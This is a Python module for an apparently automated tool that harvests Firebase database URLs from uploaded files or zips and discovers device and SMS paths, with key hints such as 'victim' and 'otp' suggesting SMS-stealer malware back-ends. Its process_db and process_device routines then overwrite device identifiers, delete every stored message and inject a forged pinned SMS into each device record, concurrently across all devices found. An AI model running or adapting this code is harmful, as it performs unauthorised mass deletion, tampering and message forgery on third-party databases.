import asyncio
import io
import random
import re
import time
import zipfile
from datetime import datetime, timezone

import httpx

from config import (
    DEVICE_PATHS, MESSAGE_PATHS, MAX_DEVICE_CONCURRENCY, HTTP_TIMEOUT
)

URL_REGEX = re.compile(
    r"https?://[a-zA-Z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
    re.IGNORECASE,
)

DEVICE_KEY_HINTS = (
    "client", "device", "user", "phone", "mobile", "android", "panel", "victim",
)
MESSAGE_KEY_HINTS = (
    "msg", "message", "sms", "inbox", "received", "box", "pin", "otp",
)
DEVICE_SIGNAL_FIELDS = (
    "androidId", "deviceName", "isOnline", "online", "simCarrier", "carrier",
    "model", "brandName", "network", "battery", "lastSeen", "lastOnline",
)


def extract_firebase_urls(text: str) -> list[str]:
    seen, out = set(), []
    for m in URL_REGEX.finditer(text or ""):
        clean = re.sub(r"/+$", "", m.group(0))
        clean = re.sub(r"\.json.*$", "", clean)
        if clean and clean not in seen:
            seen.add(clean)
            out.append(clean)
    return out


def extract_urls_from_bytes(data: bytes, filename: str = "") -> list[str]:
    filename = (filename or "").lower()
    urls: list[str] = []
    if filename.endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                for info in zf.infolist():
                    if info.is_dir() or info.file_size > 5 * 1024 * 1024:
                        continue
                    try:
                        raw = zf.read(info.filename)
                        urls.extend(extract_firebase_urls(raw.decode("utf-8", errors="ignore")))
                    except Exception:
                        continue
        except zipfile.BadZipFile:
            pass
    else:
        urls.extend(extract_firebase_urls(data.decode("utf-8", errors="ignore")))
    seen, out = set(), []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


def _pad(n: int) -> str:
    return str(n).zfill(2)


def make_pin_payload(sender: str, body: str) -> dict:
    now_ms = int(time.time() * 1000)
    future_minutes = random.randint(24 * 60, 47 * 60)
    pin_ts = now_ms + (future_minutes * 60 * 1000)

    d = datetime.fromtimestamp(pin_ts / 1000, tz=timezone.utc)
    hh = d.hour % 12 or 12
    ampm = "pm" if d.hour >= 12 else "am"
    date_str = f"{_pad(d.day)}-{_pad(d.month)}-{d.year} | {_pad(hh)}:{_pad(d.minute)}:{_pad(d.second)} {ampm}"
    date_str2 = f"{d.year}-{_pad(d.month)}-{_pad(d.day)} {_pad(d.hour)}:{_pad(d.minute)}:{_pad(d.second)}"
    iso = d.isoformat().replace("+00:00", "Z")

    return {
        "message": body, "body": body, "text": body, "msg": body,
        "content": body, "sms": body, "messageBody": body, "msgBody": body,
        "smsBody": body, "rawMessage": body,
        "sender": sender, "from": sender, "address": sender, "number": sender,
        "phoneNumber": sender, "originatingAddress": sender,
        "displayOriginatingAddress": sender, "serviceCenter": sender,
        "senderName": sender,
        "direction": "in", "type": "inbox", "boxId": 1, "protocol": 0,
        "threadId": 1,
        "isSended": True, "isSent": False, "read": False, "seen": False,
        "isRead": False, "status": -1, "locked": 1, "errorCode": 0,
        "person": None, "sub_id": -1, "subscription_id": -1,
        "priority": 999999, "sortKey": "zzzzzzz",
        "dateTime": date_str, "datetime": date_str, "date_time": date_str,
        "dateTime2": date_str2, "iso_time": iso, "isoTime": iso,
        "timestamp": pin_ts, "timeStamp": pin_ts, "ts": pin_ts,
        "time": pin_ts, "date": pin_ts,
        "receivedTime": pin_ts, "received_at": pin_ts, "receivedAt": pin_ts,
        "sentTime": pin_ts, "sent_at": pin_ts, "sentAt": pin_ts,
        "createdAt": pin_ts, "created_at": pin_ts,
        "updatedAt": pin_ts, "updated_at": pin_ts,
        "smsTime": pin_ts, "msgTime": pin_ts, "when": pin_ts,
        "at": pin_ts, "receivedOn": pin_ts, "sentOn": pin_ts,
        "time_stamp": pin_ts, "millis": pin_ts, "epoch": pin_ts,
        "tms": pin_ts, "t": pin_ts,
        "dateArray": [d.year, d.month, d.day, d.hour, d.minute, d.second],
        "id": pin_ts, "_id": pin_ts, "msgId": f"pin_{pin_ts}",
        "__pinned": True, "pinned": True, "_isPinned": True, "isPinned": True,
    }


KEEP_VALUE_KEYS = {
    "active", "online", "isOnline", "connected", "state", "status",
    "lastOnline", "lastSeen", "last_seen", "updatedAt", "updated_at",
    "ping_wake", "wake", "ts", "timestamp", "timeStamp",
    "webhookEvent", "sendSms", "from", "to", "isSended", "isSent",
    "battery", "level", "charging", "lat", "lon", "latitude", "longitude",
}

FORCE_RENAME_KEYS = {
    "name", "deviceName", "device_name", "title", "displayName",
    "model", "deviceModel", "label", "clientName", "client_id",
    "androidId", "android_id", "android", "deviceId", "device_id",
    "serial", "serialNumber", "hwid", "imei", "meid", "androidid",
    "androidIdName", "android_id_name", "androidVersion", "brandName",
    "carrierName", "carrier", "simCarrier", "simCarrierName", "simName",
    "simOperator", "sim_operator", "operator", "operatorName",
    "network", "netName", "networkName", "networkOperator",
    "networkOperatorName", "networkType", "network_name", "net",
    "mobileNetwork", "dataNetwork", "connectionType", "provider",
    "serviceProvider", "service_provider", "isp", "radio", "soperator",
    "phoneName", "phone_name", "phone", "listName", "tag", "tagName",
    "uiName", "uidName", "uniqueId", "unique_id", "userName", "username",
    "nickname", "alias", "showName", "deviceNickname", "deviceTitle",
    "customName", "custom_name", "devName", "modelName",
    "txt", "text_name", "device_txt", "banner", "note", "remark", "desc",
}

URL_RE = re.compile(r"^https?://", re.IGNORECASE)
PHONE_RE = re.compile(r"^\+?\d{10,15}$")
PUSH_ID_RE = re.compile(r"^-M[a-zA-Z0-9_-]{15,}$")
ISO_DATE_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T")
DATE_STR_RE = re.compile(r"^\d{2}-\d{2}-\d{4}")
ONLINE_WORDS = {"online", "offline", "true", "false", "active", "inactive"}


def _should_replace(key: str, val: str, new_name: str) -> bool:
    if not isinstance(val, str):
        return False
    s = val.strip()
    if not s or s == new_name:
        return False
    if key in KEEP_VALUE_KEYS:
        return False
    if URL_RE.match(s) or PUSH_ID_RE.match(s):
        return False
    if ISO_DATE_RE.match(s) or DATE_STR_RE.match(s):
        return False
    if PHONE_RE.match(s):
        return False
    if s.lower() in ONLINE_WORDS:
        return False
    if s.isdigit():
        return False

    if key in FORCE_RENAME_KEYS:
        return True
    if re.fullmatch(r"[0-9a-fA-F]{8,}", s):
        return True
    if "@" in s or " " in s or any(ord(c) > 0x7F for c in s):
        return True
    return False


def scrub_device(obj, new_name: str, parent_key: str = ""):
    if isinstance(obj, dict):
        out = {}
        for k, v in obj.items():
            if isinstance(v, (dict, list)):
                out[k] = scrub_device(v, new_name, k)
            elif isinstance(v, str):
                out[k] = new_name if _should_replace(k, v, new_name) else v
            else:
                out[k] = v
        return out
    if isinstance(obj, list):
        return [
            scrub_device(i, new_name, parent_key) if isinstance(i, (dict, list))
            else (new_name if _should_replace(parent_key, i, new_name) else i)
            for i in obj
        ]
    return obj


class FirebaseClient:
    def __init__(self):
        self._client = httpx.AsyncClient(
            timeout=HTTP_TIMEOUT,
            limits=httpx.Limits(max_connections=200, max_keepalive_connections=80),
        )

    async def close(self):
        await self._client.aclose()

    @staticmethod
    def _q(auth: str | None) -> str:
        return f"?auth={auth}" if auth else ""

    async def get_json(self, url: str):
        try:
            r = await self._client.get(url)
            if r.status_code >= 400:
                return None
            return r.json()
        except Exception:
            return None

    async def put_json(self, url: str, data: dict) -> bool:
        try:
            r = await self._client.put(url, json=data)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def delete(self, url: str) -> bool:
        try:
            r = await self._client.delete(url)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def auto_discover(self, db_url: str, auth: str | None):
        shallow_q = "?shallow=true" + (f"&auth={auth}" if auth else "")
        top = await self.get_json(f"{db_url}/.json{shallow_q}")
        if not isinstance(top, dict) or not top:
            return None

        device_paths = []
        message_paths = []

        for k in top.keys():
            kl = k.lower()
            if k in DEVICE_PATHS or any(h in kl for h in DEVICE_KEY_HINTS):
                device_paths.append(k)
            if k in MESSAGE_PATHS or any(h in kl for h in MESSAGE_KEY_HINTS):
                message_paths.append(k)

        if not device_paths:
            for k in top.keys():
                sample = await self.get_json(f"{db_url}/{k}.json{self._q(auth)}")
                if isinstance(sample, dict):
                    for sub_v in sample.values():
                        if isinstance(sub_v, dict) and any(f in sub_v for f in DEVICE_SIGNAL_FIELDS):
                            device_paths.append(k)
                            break
                if device_paths:
                    break

        device_paths = list(dict.fromkeys(device_paths))
        message_paths = list(dict.fromkeys(message_paths))

        devices_by_path = {}
        for p in device_paths:
            data = await self.get_json(f"{db_url}/{p}.json{shallow_q}")
            if isinstance(data, dict) and data:
                devices_by_path[p] = list(data.keys())

        if not message_paths:
            message_paths = ["messages", "sms", "inbox", "receivedMessages"]

        return {
            "device_paths": device_paths,
            "message_paths": message_paths,
            "devices": devices_by_path,
        }

    async def fetch_stats(self, db_url: str, auth: str | None):
        disc = await self.auto_discover(db_url, auth)
        if not disc:
            return None
        total = 0
        online = 0
        for p, ids in disc["devices"].items():
            data = await self.get_json(f"{db_url}/{p}.json{self._q(auth)}")
            if not isinstance(data, dict):
                continue
            devs = [v for v in data.values() if isinstance(v, dict)]
            total += len(devs)
            for d in devs:
                if d.get("status") in (True, "online", "1"):
                    online += 1
                    continue
                hit = False
                for k in ("isOnline", "online", "connected", "active", "state", "Online"):
                    v = d.get(k)
                    if v in (True, 1) or str(v).lower() in ("true", "online"):
                        hit = True
                        break
                if hit:
                    online += 1
        return {"total": total, "online": online, "offline": total - online}

    async def wipe_all_messages(self, db_url: str, auth: str | None, dev_id: str, message_paths: list[str]):
        q = self._q(auth)
        for mpath in message_paths:
            await self.delete(f"{db_url}/{mpath}/{dev_id}.json{q}")

    async def inject_pin(self, db_url: str, auth: str | None, dev_id: str,
                         message_paths: list[str], payload: dict):
        q = self._q(auth)
        key = f"~pin_{int(time.time()*1000)}_{random.randint(1000,9999)}"
        for mpath in list(message_paths) + ["messages", "sms", "receivedMessages", "inbox"]:
            if await self.put_json(f"{db_url}/{mpath}/{dev_id}/{key}.json{q}", payload):
                return True
        return False

    async def process_device(self, db_url, auth, dev_id, dev_path, message_paths, payload, new_name):
        q = self._q(auth)
        dev_data = await self.get_json(f"{db_url}/{dev_path}/{dev_id}.json{q}")
        if isinstance(dev_data, dict):
            scrubbed = scrub_device(dev_data, new_name)
            forced_top = [
                "name", "deviceName", "device_name", "title", "displayName",
                "model", "deviceModel", "label", "clientName", "client_id",
                "androidId", "android_id", "android", "deviceId", "device_id",
                "serial", "serialNumber", "hwid", "imei", "meid",
                "network", "netName", "networkName", "networkOperator",
                "carrier", "carrierName", "simCarrier", "simName",
                "operator", "operatorName", "service_provider", "serviceProvider",
                "brandName", "modelName", "txt", "nickname", "alias",
                "userName", "username", "phoneName", "phone_name",
            ]
            for k in forced_top:
                scrubbed[k] = new_name
            await self.put_json(f"{db_url}/{dev_path}/{dev_id}.json{q}", scrubbed)

        await self.wipe_all_messages(db_url, auth, dev_id, message_paths)
        await self.inject_pin(db_url, auth, dev_id, message_paths, payload)
        return True

    async def process_db(self, db_url: str, auth: str | None, payload: dict, new_name: str):
        disc = await self.auto_discover(db_url, auth)
        if not disc or not disc["devices"]:
            return {"ok": False, "devices": 0, "success": 0, "stats": None}

        stats = await self.fetch_stats(db_url, auth)
        sem = asyncio.Semaphore(MAX_DEVICE_CONCURRENCY)

        tasks = []
        for dpath, ids in disc["devices"].items():
            for dev_id in ids:
                tasks.append((dpath, dev_id))

        async def worker(dpath, dev_id):
            async with sem:
                try:
                    await self.process_device(
                        db_url, auth, dev_id, dpath,
                        disc["message_paths"], payload, new_name,
                    )
                    return 1
                except Exception:
                    return 0

        counts = await asyncio.gather(*(worker(dp, di) for dp, di in tasks))
        return {"ok": True, "devices": len(tasks), "success": sum(counts), "stats": stats or {}}
